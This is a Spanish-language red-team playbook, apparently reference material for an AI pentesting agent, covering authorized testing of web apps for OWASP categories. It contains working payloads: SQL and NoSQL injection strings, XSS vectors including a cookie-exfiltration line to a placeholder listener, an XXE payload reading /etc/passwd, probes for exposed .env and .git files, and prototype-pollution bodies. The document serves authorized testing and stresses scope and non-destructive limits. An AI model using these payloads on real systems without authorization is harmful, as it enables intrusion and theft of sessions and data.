> Estas recetas son referencias históricas, no cobertura OWASP completa. Para estados,
> severidad, permisos, límites y cierre rige SKILL.md. Ningún patrón aislado, error,
> demora o ausencia de bloqueo en una muestra basta para confirmar una vulnerabilidad.
> Redacta siempre secretos y PII; aplica pruebas únicamente dentro del alcance acordado.

# Playbooks de ataque — Red Team

Recetas de ataque en vivo, categoría por categoría. Cada una: **qué probar**, **cómo
confirmar** que funcionó, y **qué NO hacer**. Solo contra el target autorizado.

Herramientas útiles (usa lo que haya disponible): `curl` para peticiones crudas, un
**navegador real controlable** (Playwright/Puppeteer headless, o Claude in Chrome),
`npm audit`, `nmap`/`nuclei` si están instalados, y scripts cortos en Python/Node para
automatizar pruebas acotadas con cuentas sintéticas y el presupuesto global de SKILL.md.

**Límite de `curl` que hay que tener claro:** `curl` trae el HTML pero **no ejecuta
JavaScript**. Sirve para inyección SQL, IDOR/RLS, headers, secretos en el bundle, etc. —
todo lo que se prueba a nivel de petición/respuesta. **No sirve** para confirmar nada que
dependa de que el JS corra: XSS almacenado, XSS DOM-based, o que un payload realmente
*ejecute* en el navegador de la víctima. Que tu `<script>` aparezca reflejado en el HTML de
la respuesta NO es prueba de XSS — solo lo es que el código se ejecute en un navegador. Para
esos casos usa el navegador real (ver §5).

Regla transversal: **confirmar, no adivinar**. Usa los estados de SKILL.md: REPRODUCIDO exige efecto observado;
CONFIRMADO-POR-CÓDIGO exige ruta estática completa; falta de evidencia es PENDIENTE.

## Tabla de contenidos
1. [Inyección SQL / NoSQL](#1-inyección-sql--nosql)
2. [Autenticación y abuso de credenciales](#2-autenticación-y-abuso-de-credenciales)
3. [Arquitectura de tokens / JWT / sesión](#3-arquitectura-de-tokens--jwt--sesión)
4. [Broken Access Control / IDOR / RLS](#4-broken-access-control--idor--rls)
5. [XSS (Cross-Site Scripting)](#5-xss-cross-site-scripting)
6. [Exposición de datos sensibles](#6-exposición-de-datos-sensibles)
7. [Security Misconfiguration](#7-security-misconfiguration)
8. [XXE (XML External Entities)](#8-xxe-xml-external-entities)
9. [Deserialización insegura](#9-deserialización-insegura)
10. [Dependencias con vulnerabilidades conocidas](#10-dependencias-con-vulnerabilidades-conocidas)
11. [Logging & monitoreo insuficiente](#11-logging--monitoreo-insuficiente)

---

## 1. Inyección SQL / NoSQL

**Qué probar** — en cada input (form, query param, header, body JSON) mete metacaracteres:
- `'` solo → ¿error de SQL en la respuesta? (señal de concatenación cruda)
- `' OR 1=1--` / `' OR '1'='1` en campos de login o filtros → ¿devuelve filas que no debería?
- Boolean-based blind: `' AND 1=1--` vs `' AND 1=2--` → ¿respuestas distintas?
- Time-based blind: `'; SELECT pg_sleep(5)--` (Postgres) / `' OR SLEEP(5)--` (MySQL) → ¿la respuesta tarda 5s?
- UNION: `' UNION SELECT null,version()--` (ajusta nº de columnas) → ¿fuga de datos del motor?
- **NoSQL (Mongo)**: en JSON, `{"user":{"$ne":null},"pass":{"$ne":null}}` → ¿login sin credenciales?
- **Supabase/PostgREST**: manipula filtros de la API REST (`?id=eq.1` → `?id=gt.0`) para traer más de lo permitido; prueba si `rpc` expone funciones con SQL dinámico.

**Confirmar** — la respuesta devuelve datos que no deberías ver (todos los usuarios, versión
del motor), o una diferencia temporal reproducible respecto a controles sustenta la hipótesis. Una demora aislada no confirma inyección; evita cargas costosas y respeta el presupuesto operativo.

**Qué NO hacer** — no ejecutes `DROP`, `DELETE`, `UPDATE` ni nada destructivo en el target,
aunque la inyección lo permita. Prueba con `SELECT`/`pg_sleep` para demostrar el agujero sin
dañar datos. Reporta que el `UPDATE`/`DROP` *sería* posible, no lo ejecutes.

---

## 2. Autenticación y abuso de credenciales

Usa cuentas y credenciales sintéticas. Evalúa política de contraseñas, enumeración,
recuperación de cuenta, MFA y controles contra abuso. Respeta el presupuesto global
establecido en SKILL.md, incluyendo todos los agentes y redirecciones de la prueba.

No deduzcas ausencia de rate limiting porque varias respuestas parezcan iguales:
puede haber límites por cuenta, IP, ventana temporal, controles adaptativos o retardos.
Combina configuración/código con observaciones acotadas. Registra solamente qué ventana
se probó y detente en 429 o bloqueo. Nunca uses bases de credenciales filtradas.
Un password débil de una cuenta sintética no demuestra toma de cuentas ajenas.

En logout diferencia access token emitido, refresh token y sesión del proveedor.
Evalúa qué revocación requiere la aplicación y qué implementa realmente. Para reset,
prueba impredecibilidad, expiración y un solo uso con una cuenta propia de prueba.

## 3. Arquitectura de tokens / JWT / sesión

- Identifica dónde se guardan tokens y quién puede leerlos. Almacenamiento accesible
  a JavaScript es una consideración de hardening; demuestra la ruta de explotación
  antes de presentarlo como compromiso de sesión confirmado.
- Revisa firma, algoritmos permitidos, issuer, audience, expiración y propósito del token.
  En entorno autorizado usa tokens sintéticos alterados para verificar rechazo; no
  confundas decodificar un JWT con validar su firma.
- Adapta duración de access token al riesgo, sin umbral universal de 10-15 minutos.
- Comprueba rotación y replay contra las excepciones del proveedor. Un segundo uso de
  refresh permitido dentro del intervalo documentado no prueba una vulnerabilidad.
- Verifica atributos de cookies y defensa CSRF según arquitectura. @supabase/ssr no
  implica HttpOnly; no propongas migraciones que rompan el cliente de navegador.
- Un JWT aún válido después del logout no prueba por sí mismo que el logout sea cosmético.
  Investiga revocación de refresh/sesión y requisitos de acciones sensibles.

Clasifica como REPRODUCIDO solo con efecto de seguridad observado; una ruta completa
estática es CONFIRMADO-POR-CÓDIGO, y falta de evidencia es PENDIENTE.

---

## 4. Broken Access Control / IDOR / RLS

**La #1 del OWASP 2021. Priorízala.** Especialmente crítica en apps multi-tenant (varios
clientes u organizaciones compartiendo una misma base de datos).

**Qué probar**:
- **IDOR (Insecure Direct Object Reference)**: como usuario A, encuentra una petición con un
  id (`/api/orders/1001`, `?user_id=5`). Cámbialo (`1002`, `6`) → ¿ves datos de otro usuario?
- **Escalada horizontal**: logueado como usuario normal, accede a recursos de otro usuario
  del mismo nivel.
- **Escalada vertical**: accede a rutas de admin (`/admin`, `/dashboard/admin`) siendo user
  normal, o sin sesión. Prueba forced browsing a rutas típicas.
- **Bypass de RLS en Supabase (crítico)**: con la **anon key** (visible en el bundle del
  frontend), llama directo a la API REST de Supabase saltándote la UI:
  `curl "https://<proj>.supabase.co/rest/v1/<tabla>?select=*" -H "apikey: <anon>" -H "Authorization: Bearer <jwt-usuario>"`.
  Si RLS está bien, solo ves *tus* filas. Si devuelve filas de otros tenants → RLS rota,
  hallazgo CRÍTICO. Prueba tabla por tabla — basta que una falle.
- **Métodos no protegidos**: ¿el `GET` valida permisos pero el `POST`/`DELETE` no?
- **Mass assignment**: en un update de perfil, agrega `"role":"admin"` al body → ¿te asciende?

**Confirmar** — viste/modificaste datos que no te pertenecen. Recorta la respuesta como
evidencia (sin exponer datos personales reales de terceros en el reporte — resume "devolvió
N filas de otro tenant").

---

## 5. XSS (Cross-Site Scripting)

> **Confirma XSS con un navegador real, no con `curl`.** `curl` te muestra si el payload
> aparece *reflejado* en el HTML, pero eso no es XSS — XSS es que el código se **ejecute**.
> Un payload puede aparecer en la respuesta y aun así no ejecutarse (framework que lo escapa
> al render, CSP que lo bloquea), y al revés, un XSS DOM-based ni siquiera aparece en el HTML
> que devuelve el servidor. La única prueba válida es un navegador que corra el JS. Usa
> Playwright/Puppeteer headless, o Claude in Chrome si lo tienes.

**Qué probar** — en cada campo que se re-muestre (comentarios, nombre de perfil, búsqueda,
cualquier cosa reflejada en la respuesta) y en cada sink de JS del cliente:
- **Reflejado**: en un query param `?q=<script>alert(1)</script>` → carga la URL en el
  navegador y mira si ejecuta.
- **Almacenado (más grave)**: guarda un comentario con `<img src=x onerror=alert(1)>` como
  usuario A; luego **abre la página con un segundo contexto/usuario (B)** y confirma si
  ejecuta al renderizarse. Este flujo de "guardar como A, ver como B" es imposible con `curl`
  y es donde vive el XSS almacenado real.
- **DOM-based**: fuentes del cliente que llegan a un sink sin sanitizar —
  `location.hash`/`location.search`/`postMessage` → `innerHTML`, `document.write`,
  `eval`, `dangerouslySetInnerHTML`. Ej: `https://target/#<img src=x onerror=alert(1)>`. El
  payload nunca toca el servidor, así que **solo** se ve con navegador.
- **Payloads que evaden filtros básicos**: `<svg onload=alert(1)>`, `"><script>...`,
  `javascript:` en hrefs, variantes con mayúsculas/encoding.
- **Robo de cookie (demostrativo)**: `<script>new Image().src='//TU-LISTENER/?c='+document.cookie</script>`
  contra **tu propio** listener local → confirma si la sesión es robable. Si la cookie es
  `httpOnly`, `document.cookie` NO la incluye — esa es justo la defensa.
- **CSP**: mira el header `Content-Security-Policy`. ¿Existe? ¿Permite `unsafe-inline`? Una
  CSP estricta puede neutralizar un XSS que igual existe en el código — repórtalo como
  mitigado, no como inexistente.

**Receta de confirmación con navegador (Playwright)** — el truco es cazar el `dialog` que
dispara `alert()`, o un canario que setee una variable global. Si el handler se dispara, hay
ejecución de JS → REPRODUCIDO:

```js
// npm i playwright && npx playwright install chromium
const { chromium } = require('playwright');

(async () => {
  const browser = await chromium.launch();          // headless
  const page = await browser.newPage();

  let fired = false;
  page.on('dialog', async d => { fired = true; await d.dismiss(); }); // caza alert()

  // Reflejado o DOM-based: cargar la URL con el payload
  await page.goto('http://localhost:3000/buscar?q=<img src=x onerror=alert(1)>',
                  { waitUntil: 'networkidle' });

  // (Alternativa a alert: canario. Payload = <img src=x onerror=window.__xss=1>)
  const canary = await page.evaluate(() => window.__xss === 1);

  console.log('XSS ejecutado:', fired || canary);   // true = REPRODUCIDO
  await browser.close();
})();
```

Para **XSS almacenado**, hazlo en dos pasos con dos contextos de navegador: en el primero
autentícate como A y envía el payload por el form; en el segundo (usuario B o anónimo) navega
a la vista donde se muestra y corre el mismo `page.on('dialog', ...)`. Si dispara al ver
como B, es almacenado y REPRODUCIDO.

**Confirmar** — el `dialog`/canario se disparó en el navegador, o tu listener recibió la
cookie. Adjunta como evidencia el payload, la URL/campo, y el resultado del script (fired:
true). En apps React el XSS suele aparecer solo por `dangerouslySetInnerHTML` o inyección en
`href`/`src` — búscalo en el código y confírmalo en el navegador.

**Qué NO hacer** — el listener de robo de cookie apunta a *tu* endpoint de prueba local,
nunca a un servidor externo real de exfiltración. No dejes payloads XSS almacenados
persistidos en el target después de la prueba — bórralos al terminar.

---

## 6. Exposición de datos sensibles

**Qué probar**:
- **HTTP vs HTTPS**: ¿el login/API viaja por `http://`? Datos en texto plano interceptables.
  ¿Hay header `Strict-Transport-Security`?
- **Contraseñas en texto plano**: si accediste a la BD (vía §1 o §4), ¿las passwords están
  hasheadas (`$2b$...` bcrypt / argon2) o en claro? En claro = catástrofe.
- **Secretos en el bundle del frontend**: baja el JS del cliente y busca `service_role`,
  `sk_live`, API keys privadas, secretos JWT. `curl` del bundle + `grep -iE "secret|api.?key|service_role|sk_live|password"`.
- **Tokens/PII en la URL**: ¿el token o datos personales van en query string? (quedan en logs
  e historial).
- **`.env`, `.git`, backups expuestos**: `curl http://target/.env`, `/.git/config`,
  `/backup.sql` → ¿responden 200?
- **Respuestas con datos de más**: ¿la API de perfil devuelve el hash de la contraseña, tokens
  internos, campos que el cliente no necesita?

**Confirmar** — obtuviste un secreto/PII que no deberías tener acceso.

---

## 7. Security Misconfiguration

**Qué probar**:
- **Errores verbosos**: fuerza un error (input inválido, ruta rara) → ¿la respuesta muestra
  stack trace, rutas de archivos, versión del framework, query SQL? Eso mapea la infra.
- **Headers de seguridad ausentes**: revisa con `curl -I`: `X-Frame-Options`,
  `X-Content-Type-Options: nosniff`, `Content-Security-Policy`, `Strict-Transport-Security`,
  `Referrer-Policy`. Cuáles faltan.
- **CORS permisivo**: `curl -H "Origin: https://evil.com" -I` → ¿responde
  `Access-Control-Allow-Origin: *` o refleja cualquier origen con credenciales?
- **Credenciales/paneles por defecto**: paneles de admin, Swagger/API docs, endpoints de
  debug expuestos en producción.
- **Métodos HTTP de más**: `OPTIONS`, `TRACE`, `PUT` habilitados sin necesidad.
- **Supabase**: ¿la `service_role key` (la que salta RLS) está en algún lado del cliente? Debe
  vivir **solo** en el servidor.

**Confirmar** — la respuesta expone info interna, o el header peligroso está presente/ausente.

---

## 8. XXE (XML External Entities)

Aplica solo si la app **procesa XML** (SOAP, uploads XML, SVG, algunos formatos de doc).
**Qué probar** — si hay un endpoint que parsea XML, envía:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
```
Si la respuesta incluye el contenido de `/etc/passwd` (Unix) o `C:\Windows\win.ini`
(Windows), el parser resuelve entidades externas → REPRODUCIDO. Prueba también SSRF vía
entidad apuntando a una URL interna.

**Qué NO hacer** — no apuntes a archivos sensibles reales más allá de lo necesario para
demostrar; `/etc/passwd` es el clásico inofensivo para probar el punto.

---

## 9. Deserialización insegura

**Qué probar** — si la app deserializa data del usuario (objetos serializados, JSON que se
convierte en objetos de dominio, cookies serializadas):
- **Prototype pollution (Node/JS)**: en un body JSON, `{"__proto__":{"isAdmin":true}}` o
  `{"constructor":{"prototype":{"isAdmin":true}}}` → ¿contamina objetos y cambia comportamiento?
- **Tampering de objeto serializado**: modifica campos de un objeto serializado (ej. un
  `role` embebido) y reenvía.
- Gadget chains en deserializadores inseguros (Java `readObject`, PHP `unserialize`,
  Python `pickle`) — si el stack los usa sobre input no confiable.

**Confirmar** — lograste cambiar comportamiento (privilegios, lógica) manipulando la data
deserializada. Nota: frameworks modernos suelen bloquear esto de fábrica; si no reproduce,
márcalo PENDIENTE si falta evidencia; si la ruta está demostrada estáticamente, usa
CONFIRMADO-POR-CÓDIGO. Registra como HARDENING cualquier recomendación sin ruta confirmada.

---

## 10. Dependencias con vulnerabilidades conocidas

**Qué probar** — no es ataque en vivo, es análisis de dependencias:
- Node: `npm audit` (o `pnpm audit` / `yarn audit`) en la raíz del proyecto. Anota
  vulnerabilidades **High/Critical** con CVE.
- Comprueba versiones contra CVEs conocidos (estilo Log4Shell): librerías de logging, de
  parseo, de auth desactualizadas.
- OWASP Dependency-Check si está disponible.
- Revisa también runtime/OS si el usuario lo controla (parches pendientes).

**Confirmar** — el `audit` reporta CVEs explotables. Cita el paquete, versión, CVE y severidad.
Si una vuln crítica tiene PoC público y el target la usa, súbele la prioridad.

---

## 11. Logging & monitoreo insuficiente

**Qué probar** — esta se valida *mientras* haces los otros ataques:
- Después de las pruebas de autenticación (§2) y las inyecciones (§1), pregunta: ¿la app **registró** esos
  intentos? ¿Hay alertas? Si el usuario te da acceso a los logs, revisa si tus ataques
  dejaron rastro.
- ¿Se registran eventos de auth (login, logout, fallos, cambios de permiso)?
- ¿Los logs guardan datos sensibles en claro (passwords, tokens)? Eso es a la vez fuga (§6).
- ¿Los logs están protegidos o cualquiera los lee?

**Evaluar** — usa los intentos sintéticos ya realizados dentro del presupuesto global
(por defecto, máximo 20 solicitudes por hipótesis); no generes intentos adicionales
solo para alcanzar una cifra. Comprueba el destino de logs, latencia de ingestión,
permisos de lectura y reglas/umbrales de alertas antes de concluir que falta registro.
No ver una alerta en esa muestra no demuestra ausencia de detección. Si no tienes
visibilidad suficiente, marca PENDIENTE. Distingue deficiencias de hardening de un
fallo de seguridad confirmado y sustenta su impacto.
